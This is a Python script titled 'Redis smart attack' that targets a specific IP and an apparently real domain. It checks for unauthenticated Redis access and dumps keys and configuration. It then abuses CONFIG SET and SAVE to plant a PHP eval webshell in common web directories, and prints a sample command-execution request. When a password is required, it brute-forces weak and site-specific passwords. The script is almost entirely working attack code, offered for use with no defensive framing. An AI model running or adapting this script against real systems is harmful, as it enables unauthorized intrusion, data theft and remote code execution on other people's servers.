# -*- coding: utf-8 -*-
"""
Redis 智能攻击 - 使用正确的Redis协议
"""

import socket
import time

target = "198.18.0.18"
port = 6379

print("="*80)
print("🎯 REDIS SMART ATTACK")
print("="*80)
print(f"Target: {target}:{port}")
print()

def send_redis_command(sock, *args):
    """发送Redis命令（RESP协议）"""
    command = f"*{len(args)}\r\n"
    for arg in args:
        arg_str = str(arg)
        command += f"${len(arg_str)}\r\n{arg_str}\r\n"
    sock.send(command.encode())
    return sock.recv(4096).decode('utf-8', errors='ignore')

# 测试1: 无密码连接
print("[Test 1] No password connection")
print("-"*80)
try:
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(5)
    sock.connect((target, port))
    print("✅ TCP connection established")
    
    # 发送PING
    response = send_redis_command(sock, "PING")
    print(f"PING response: {response.strip()}")
    
    if "+PONG" in response:
        print("✅ Redis响应正常，无需密码！")
        
        # 获取INFO
        print("\n[Getting Redis INFO...]")
        response = send_redis_command(sock, "INFO")
        if response:
            lines = response.split('\n')
            for line in lines[:20]:
                if line.strip() and not line.startswith('$'):
                    print(f"   {line.strip()}")
        
        # 获取所有keys
        print("\n[Getting all keys...]")
        response = send_redis_command(sock, "KEYS", "*")
        print(f"Keys response: {response[:200]}")
        
        # 获取配置
        print("\n[Getting config...]")
        response = send_redis_command(sock, "CONFIG", "GET", "dir")
        print(f"dir: {response}")
        
        response = send_redis_command(sock, "CONFIG", "GET", "dbfilename")
        print(f"dbfilename: {response}")
        
        # 尝试写入webshell
        print("\n[Attempting webshell injection...]")
        web_dirs = [
            '/var/www/html',
            '/usr/share/nginx/html',
            '/www',
            '/home/www'
        ]
        
        for web_dir in web_dirs:
            try:
                print(f"\nTrying: {web_dir}")
                
                # 设置目录
                response = send_redis_command(sock, "CONFIG", "SET", "dir", web_dir)
                print(f"   SET dir: {response.strip()}")
                
                if "+OK" in response:
                    # 设置文件名
                    response = send_redis_command(sock, "CONFIG", "SET", "dbfilename", "shell.php")
                    print(f"   SET dbfilename: {response.strip()}")
                    
                    # 写入webshell
                    shell = '\n\n<?php @eval($_POST["cmd"]); ?>\n\n'
                    response = send_redis_command(sock, "SET", "webshell", shell)
                    print(f"   SET webshell: {response.strip()}")
                    
                    # 保存
                    response = send_redis_command(sock, "SAVE")
                    print(f"   SAVE: {response.strip()}")
                    
                    if "+OK" in response:
                        print(f"\n   🔥 WEBSHELL WRITTEN!")
                        print(f"   📍 {web_dir}/shell.php")
                        print(f"   🌐 http://51cg1.com/shell.php")
                        print(f"   💉 POST: cmd=system('id');")
                        break
            except Exception as e:
                print(f"   ❌ {e}")
        
        print("\n🎯 REDIS BREACH SUCCESSFUL!")
        
    elif "-NOAUTH" in response or "-ERR" in response:
        print("❌ Redis需要密码认证")
        
        # 测试2: 弱密码爆破
        print("\n[Test 2] Weak password brute force")
        print("-"*80)
        
        passwords = [
            'redis',
            '123456',
            'admin',
            'password',
            'redis123',
            '123456789',
            'root',
            '51cg1',
            '51cg1.com',
            'typecho',
        ]
        
        for pwd in passwords:
            try:
                sock2 = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock2.settimeout(3)
                sock2.connect((target, port))
                
                # 发送AUTH命令
                response = send_redis_command(sock2, "AUTH", pwd)
                print(f"Testing {pwd}: {response.strip()}")
                
                if "+OK" in response:
                    print(f"\n✅ PASSWORD FOUND: {pwd}")
                    
                    # 获取keys
                    response = send_redis_command(sock2, "KEYS", "*")
                    print(f"Keys: {response[:100]}")
                    
                    sock2.close()
                    break
                
                sock2.close()
            except Exception as e:
                print(f"Error testing {pwd}: {e}")
        else:
            print("\n❌ All passwords failed")
    
    sock.close()
    
except socket.timeout:
    print("❌ Connection timeout - Redis可能配置了密码或绑定到localhost")
except ConnectionRefusedError:
    print("❌ Connection refused - Redis未运行或端口被过滤")
except Exception as e:
    print(f"❌ Error: {e}")

print("\n" + "="*80)
